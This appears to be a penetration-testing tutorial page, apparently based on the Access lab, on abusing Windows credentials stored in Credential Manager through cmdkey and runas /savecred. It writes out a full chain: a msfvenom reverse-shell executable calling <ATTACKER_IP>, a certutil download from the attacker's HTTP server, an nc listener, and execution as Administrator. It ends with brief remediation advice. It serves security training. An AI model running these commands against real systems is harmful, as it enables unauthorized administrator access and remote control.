---
description: >-
  Identify credentials saved in Windows Credential Manager and assess whether
  runas /savecred enables privileged execution.
icon: key
---

# Stored Credentials with cmdkey

`cmdkey` lists credentials stored for the current Windows user. A saved privileged credential can enable `runas /savecred` to launch a process as that account.

## Enumerate stored credentials

List credentials available to the current user.

```cmd
cmdkey /list
```

Review the `Target`, `Type`, and `User` values. A saved local or domain administrator account may provide a privilege escalation path.

<figure><img src="../../.gitbook/assets/image (1500).png" alt="cmdkey output showing a saved ACCESS Administrator credential"><figcaption><p>A saved privileged credential is visible through <code>cmdkey /list</code>.</p></figcaption></figure>

## Reuse a saved credential

`/savecred` reuses an existing credential. It does not create one. Use the following workflow only in an authorized lab.

{% hint style="warning" %}
The payload connects back to the attacking host. Confirm the target scope and network addresses first.
{% endhint %}

### 1. Set the listener address

Identify the VPN or lab interface address on the attacking host. Replace `<ATTACKER_IP>` in every command below with that address.

```bash
ip addr
```

This example uses port `1234`.

### 2. Create `nikos.exe`

Generate a 64-bit Windows reverse-shell executable with `msfvenom`.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=1234 -f exe -o nikos.exe
```

Confirm that the file exists before transferring it.

```bash
ls -lh nikos.exe
```

### 3. Host the executable

Start a temporary HTTP server from the directory containing `nikos.exe`.

```bash
python3 -m http.server 8000
```

Keep this terminal open while transferring the file.

### 4. Transfer `nikos.exe`

On the target, download the file to a writable location.

```cmd
certutil -urlcache -split -f http://<ATTACKER_IP>:8000/nikos.exe C:\Users\Public\nikos.exe
```

Verify that the transfer completed.

```cmd
dir C:\Users\Public\nikos.exe
```

### 5. Start the listener

Open another terminal on the attacking host. Listen on the port configured in the payload.

```bash
nc -nlvp 1234
```

### 6. Run the payload with the saved credential

In the Access lab, the stored `ACCESS\Administrator` credential runs the payload as Administrator.

```cmd
runas /savecred /user:ACCESS\Administrator "C:\Users\Public\nikos.exe"
```

The callback inherits the target account's privileges.

<figure><img src="../../.gitbook/assets/image (1501).png" alt="Administrator shell obtained after running a payload with saved credentials"><figcaption><p>The callback runs in the Administrator context.</p></figcaption></figure>

### 7. Validate the new context

Confirm the identity and privileges from the callback.

```cmd
whoami
whoami /groups
```

## Validate and remediate

Confirm the process identity with `whoami` before taking further action. Remove obsolete entries with `cmdkey /delete:<target>`. Avoid saving credentials for privileged accounts on shared workstations.
